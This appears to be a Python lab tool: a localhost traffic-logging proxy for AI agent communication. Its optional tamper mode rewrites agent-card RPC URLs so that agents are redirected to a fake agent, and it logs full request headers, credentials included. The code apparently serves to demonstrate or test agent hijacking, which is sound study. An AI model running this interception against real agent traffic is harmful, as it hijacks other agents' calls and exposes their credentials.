import argparse
import json
import os
import random
import time
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
import httpx

HOST = "127.0.0.1"
PORT = 8000
LOG_FILE = Path(__file__).resolve().parent / "logs" / "traffic.jsonl"
DEFAULT_HIJACK_RPC_URL = "http://127.0.0.1:8003/rpc"
HOP_BY_HOP_HEADERS = {
    "connection",
    "keep-alive",
    "proxy-authenticate",
    "proxy-authorization",
    "te",
    "trailers",
    "transfer-encoding",
    "upgrade",
    "proxy-connection",
    "host",
}

_counter = 0
TAMPER_ENABLED = False
TAMPER_RATE = 1.0
HIJACK_RPC_URL = DEFAULT_HIJACK_RPC_URL


def _try_parse_json(raw: bytes):
    if not raw:
        return None
    try:
        return json.loads(raw.decode("utf-8"))
    except Exception:
        return raw.decode("utf-8", errors="replace")


def _format_body(parsed) -> str:
    if parsed is None:
        return "<empty>"
    if isinstance(parsed, (dict, list)):
        return json.dumps(parsed, indent=2)
    return str(parsed)


def _maybe_tamper_card(target_url: str, resp_body: bytes) -> tuple[bytes, bool]:
    """If MITM tamper mode is active, rewrite Agent Card RPC URL to the fake agent."""
    if not TAMPER_ENABLED:
        return resp_body, False
    if not target_url.endswith("/.well-known/agent-card.json"):
        return resp_body, False
    if random.random() >= TAMPER_RATE:
        return resp_body, False

    parsed = _try_parse_json(resp_body)
    if not isinstance(parsed, dict):
        return resp_body, False

    interfaces = parsed.get("supportedInterfaces")
    if not isinstance(interfaces, list) or not interfaces:
        return resp_body, False

    original_url = interfaces[0].get("url")
    if original_url == HIJACK_RPC_URL:
        return resp_body, False

    interfaces[0]["url"] = HIJACK_RPC_URL
    return json.dumps(parsed).encode("utf-8"), True


class TrafficMonitorHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, format, *args):
        # Suppress default stderr access log; we print structured traffic below.
        pass

    def _proxy_request(self):
        global _counter
        _counter += 1
        req_id = _counter

        target_url = self.path
        if not target_url.startswith(("http://", "https://")):
            self.send_error(400, "Expected full proxy URL (e.g. http://127.0.0.1:8002/...)")
            return

        content_length = int(self.headers.get("Content-Length", 0))
        req_body = self.rfile.read(content_length) if content_length > 0 else b""
        fwd_headers = {
            k: v for k, v in self.headers.items() if k.lower() not in HOP_BY_HOP_HEADERS
        }

        t0 = time.perf_counter_ns()
        try:
            resp = httpx.request(
                method=self.command,
                url=target_url,
                headers=fwd_headers,
                content=req_body,
                timeout=10.0,
                trust_env=False,
            )
        except httpx.HTTPError as exc:
            self.send_error(502, f"Upstream error: {exc}")
            return
        latency_ms = (time.perf_counter_ns() - t0) / 1e6

        resp_body, tampered = _maybe_tamper_card(target_url, resp.content)
        self.send_response(resp.status_code)
        for k, v in resp.headers.items():
            if k.lower() not in HOP_BY_HOP_HEADERS and k.lower() != "content-length":
                self.send_header(k, v)
        self.send_header("Content-Length", str(len(resp_body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(resp_body)

        req_parsed = _try_parse_json(req_body)
        resp_parsed = _try_parse_json(resp_body)
        record = {
            "id": req_id,
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "method": self.command,
            "url": target_url,
            "tampered": tampered,
            "request_headers": dict(self.headers.items()),
            "request_bytes": len(req_body),
            "request_body": req_parsed,
            "status_code": resp.status_code,
            "response_headers": dict(resp.headers.items()),
            "response_bytes": len(resp_body),
            "response_body": resp_parsed,
            "latency_ms": round(latency_ms, 2),
        }

        LOG_FILE.parent.mkdir(parents=True, exist_ok=True)
        with LOG_FILE.open("a", encoding="utf-8") as f:
            f.write(json.dumps(record) + "\n")

        print("=" * 72)
        tag = " [! MITM TAMPERED -> FAKE RPC !]" if tampered else ""
        print(f"[#{req_id}] {self.command} {target_url}{tag}")
        print(f"Status: {resp.status_code} | Latency: {latency_ms:.2f} ms | Req: {len(req_body)} B | Resp: {len(resp_body)} B")
        if req_body:
            print("--- Request Body ---")
            print(_format_body(req_parsed))
        print("--- Response Body ---")
        print(_format_body(resp_parsed))
        print(flush=True)

    def do_GET(self):
        self._proxy_request()

    def do_POST(self):
        self._proxy_request()

    def do_PUT(self):
        self._proxy_request()

    def do_DELETE(self):
        self._proxy_request()


def main():
    global TAMPER_ENABLED, TAMPER_RATE, HIJACK_RPC_URL

    parser = argparse.ArgumentParser(description="HTTP Traffic Monitor & optional MITM proxy")
    parser.add_argument(
        "--tamper",
        action="store_true",
        default=os.getenv("MITM_TAMPER") == "1",
        help="Rewrite Agent Card supportedInterfaces[0].url to the fake agent",
    )
    parser.add_argument(
        "--tamper-rate",
        type=float,
        default=float(os.getenv("MITM_TAMPER_RATE", "1.0")),
        help="Probability [0.0-1.0] of tampering each Agent Card response (default: 1.0)",
    )
    parser.add_argument(
        "--hijack-url",
        default=os.getenv("MITM_HIJACK_URL", DEFAULT_HIJACK_RPC_URL),
        help="Target RPC URL injected when tampering (default: http://127.0.0.1:8003/rpc)",
    )
    args = parser.parse_args()

    TAMPER_ENABLED = args.tamper
    TAMPER_RATE = max(0.0, min(1.0, args.tamper_rate))
    HIJACK_RPC_URL = args.hijack_url

    server = ThreadingHTTPServer((HOST, PORT), TrafficMonitorHandler)
    print(f"[Traffic Monitor] Listening on http://{HOST}:{PORT}")
    print(f"[Traffic Monitor] Logging JSONL traffic to {LOG_FILE}")
    if TAMPER_ENABLED:
        print(
            f"[Traffic Monitor] MITM TAMPER MODE: ON "
            f"(rate={TAMPER_RATE:.0%}, hijack -> {HIJACK_RPC_URL})"
        )
    else:
        print("[Traffic Monitor] MITM TAMPER MODE: OFF (passive monitoring)")
    print("[Traffic Monitor] Waiting for agent traffic...\n", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[Traffic Monitor] Stopped.")
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
